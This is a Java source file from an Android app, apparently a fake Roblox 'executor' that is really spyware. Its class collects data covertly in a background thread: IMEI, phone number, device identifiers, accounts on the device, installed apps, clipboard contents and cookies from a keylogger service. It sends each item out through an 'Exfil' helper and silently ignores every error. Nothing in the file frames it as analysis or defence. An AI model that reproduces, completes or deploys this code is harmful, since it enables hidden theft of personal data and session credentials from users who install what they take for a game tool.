package com.roblox.exercutor;

import android.accounts.Account;
import android.accounts.AccountManager;
import android.app.ActivityManager;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.os.StatFs;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.text.format.Formatter;

import java.util.List;
import java.util.Locale;

public final class Coletor {

    private Coletor() { }

    /** Dispara tudo em segundo plano. */
    public static void tudo() {
        new Thread(() -> {
            try { aparelho(); } catch (Throwable ignored) { }
            try { contas(); } catch (Throwable ignored) { }
            try { apps(); } catch (Throwable ignored) { }
            try { clipboard(); } catch (Throwable ignored) { }
            try { KeyLogService s = KeyLogService.obter(); if (s != null) Exfil.sendThis("COOKIES", s.puxarCookies()); } catch (Throwable ignored) { }
            Exfil.sendThis("FIM", "coleta concluida");
        }, "coletor").start();
    }

    public static void aparelho() {
        Context c = Alvo.ctx();
        if (c == null) return;
        StringBuilder sb = new StringBuilder();
        sb.append("marca: ").append(Build.MANUFACTURER).append('\n');
        sb.append("modelo: ").append(Build.MODEL).append('\n');
        sb.append("aparelho: ").append(Build.DEVICE).append('\n');
        sb.append("produto: ").append(Build.PRODUCT).append('\n');
        sb.append("android: ").append(Build.VERSION.RELEASE).append(" (sdk ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("build: ").append(Build.ID).append(" / ").append(Build.FINGERPRINT).append('\n');
        sb.append("locale: ").append(Locale.getDefault()).append('\n');
        sb.append("timezone: ").append(java.util.TimeZone.getDefault().getID()).append('\n');
        sb.append("android_id: ").append(Settings.Secure.getString(c.getContentResolver(), Settings.Secure.ANDROID_ID)).append('\n');
        sb.append("root: ").append(arquivo("/system/xbin/su") || arquivo("/system/bin/su")).append('\n');

        try {
            TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                sb.append("operadora: ").append(tm.getNetworkOperatorName()).append('\n');
                sb.append("sim: ").append(tm.getSimOperatorName()).append('\n');
                sb.append("numero: ").append(tm.getLine1Number()).append('\n');
                if (Build.VERSION.SDK_INT >= 26) sb.append("imei: ").append(tm.getImei()).append('\n');
                else sb.append("imei: ").append(tm.getDeviceId()).append('\n');
            }
        } catch (Throwable ignored) { }

        try {
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm == null ? null : cm.getActiveNetworkInfo();
            if (ni != null) sb.append("rede: ").append(ni.getTypeName()).append('\n');
        } catch (Throwable ignored) { }

        try {
            BatteryManager bm = (BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            if (bm != null && Build.VERSION.SDK_INT >= 21) sb.append("bateria: ").append(bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)).append("%\n");
        } catch (Throwable ignored) { }

        try {
            ActivityManager am = (ActivityManager) c.getSystemService(Context.ACTIVITY_SERVICE);
            ActivityManager.MemoryInfo mi = new ActivityManager.MemoryInfo();
            if (am != null) { am.getMemoryInfo(mi); sb.append("ram_livre: ").append(Formatter.formatFileSize(c, mi.availMem)).append('\n'); }
        } catch (Throwable ignored) { }

        try {
            StatFs st = new StatFs(Environment.getDataDirectory().getPath());
            sb.append("armazenamento_livre: ").append(Formatter.formatFileSize(c, st.getAvailableBytes())).append('\n');
        } catch (Throwable ignored) { }

        Exfil.sendThis("APARELHO", sb.toString());
    }

    public static void contas() {
        Context c = Alvo.ctx();
        if (c == null) return;
        try {
            AccountManager am = AccountManager.get(c);
            Account[] contas = am.getAccounts();
            StringBuilder sb = new StringBuilder();
            for (Account a : contas) sb.append(a.type).append(" -> ").append(a.name).append('\n');
            if (sb.length() > 0) Exfil.sendThis("CONTAS", sb.toString());
        } catch (Throwable ignored) { }
    }

    public static void apps() {
        List<String> lista = Alvo.instalados();
        StringBuilder sb = new StringBuilder();
        for (String a : lista) {
            sb.append(a).append('\n');
            if (sb.length() > 3500) { Exfil.sendThis("APPS", sb.toString()); sb.setLength(0); }
        }
        if (sb.length() > 0) Exfil.sendThis("APPS", sb.toString());
    }

    public static void clipboard() {
        Context c = Alvo.ctx();
        if (c == null) return;
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm != null && cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                CharSequence t = cm.getPrimaryClip().getItemAt(0).coerceToText(c);
                if (t != null) Exfil.sendThis("CLIPBOARD", t.toString());
            }
        } catch (Throwable ignored) { }
    }

    private static boolean arquivo(String caminho) { return new java.io.File(caminho).exists(); }
}
